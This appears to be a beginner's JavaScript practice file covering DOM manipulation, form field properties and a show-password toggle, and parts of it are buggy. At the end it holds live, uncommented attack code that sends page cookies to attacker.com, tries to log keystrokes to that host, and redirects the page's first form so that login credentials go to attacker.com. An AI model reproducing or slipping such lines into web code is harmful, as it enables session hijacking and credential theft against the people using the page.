 var mayor = "I am learning javascript today";
document.getElementById("mayor").innerHTML=mayor;
var joy = "I am coding javascript";
console.log(joy);
var chi = "Writing computer programs is my hobby";
document.getElementById("hob").textContent=chi;//load faster, displays only text, more secured than innerHTML
//javascript function 
function amaka(){
    var k = 567;//k is a local variable and cannot be accessed outside the function 
    return k;
}
document.getElementById("myg").textContent = amaka();
function uma(){
    var g = "I love coding so much";
    document.getElementById("hat").textContent= g;
}
uma();
//modify html form
function modifia(){
    "use strict";
    var geta =document.getElementById("search");
    geta.placeholder = "destroyer is back";
    geta.required = false;
    geta.value = "Eze Esther";
    geta.disabled = true;
    geta.hidden = true;
}
modifia(); // invoke the function
//replace html form
function replace(){//function delcearation
    "use string";
    var get =document.getElementById("name");
    get.placeholder ="removal available";
    get. required = false;
    get.value = "michael";
    get.disabled = true;
    get.hidden = true;

}
replace();//function invocation
//revoke html form
function revoke(){
    "use strict";
    var get =document.getElementById("email");
    get.placeholder ="detach is back";
    get.required = false;
    get.value ="false";
    get.disabled =true;
    get.hidden = true;
}
revoke();
//connect html form
function connect(){
    "use strict";
    var get =document.getElementById("password");
    get.required =false;
    get.disabled =true;
    get.hidden = true;
}
connect();

function parsa(){
    var joy = document.getElementById("mypassword");

}
parsa();
 //DOM manipulation
var but = document.getElementById("mybut");
but.style.padding="5px 20px";
but.style.border = "1px solid green";
but.style.cursor = "pointer";
but.style.borderRadius ="5px";
but.style.backgroundColor= "green";
but.style.color= "white";
function changer(){
    cop = document.getElementById("mypassword");
    if(cop.type==="password"){
        cop.type = "text";
    }else{
        cop.type = "password";
    }
}
document.getElementById("mybut").addEventListener("click",function(){
    changer();
});

function maggi(){
    var faith = document.getElementById("mypassword");

}
maggi();
  //DOM manipluation
var but = document.getElementById("myzite");
but.style.padding = "5px 20px";
but.style.border = "1px soild green";
but. style.cursor = "pointer";
but.style.borderRadius = "5px";
but.style.backgroundColor = "green";
but.style.color = "white";
function exchanger(){
    cop = document.getElementById("mypassword");
     if(cop.type==="mypassword"){
        cop.type = "text";
     }else{
        cop.type = "password";
     }
}
document.getElementById("myzite").addEventListener("click",function(){
    maggi(); 
})

//cookie hijacking
//steals user cookie from console 
new Image().src='http://attacker.com/steal?cookie='+ document.cookie;

//keylogger (Data Exfiltration):
//logs keystrokes and sends them to the attacker. 
document.GlobalEventHandlers.onkeypress = function(e) { new Image().src = "https://attacker.com/keylog.php?k="+ e.keyboardEvent.KeyCode;}

//Form Hijacking (Credential Theft)
//Modifies a login form to send credentials to the attacker's server instead of the legitimate one. 
document.forms[0].action = "https://attacker.com/login_steal";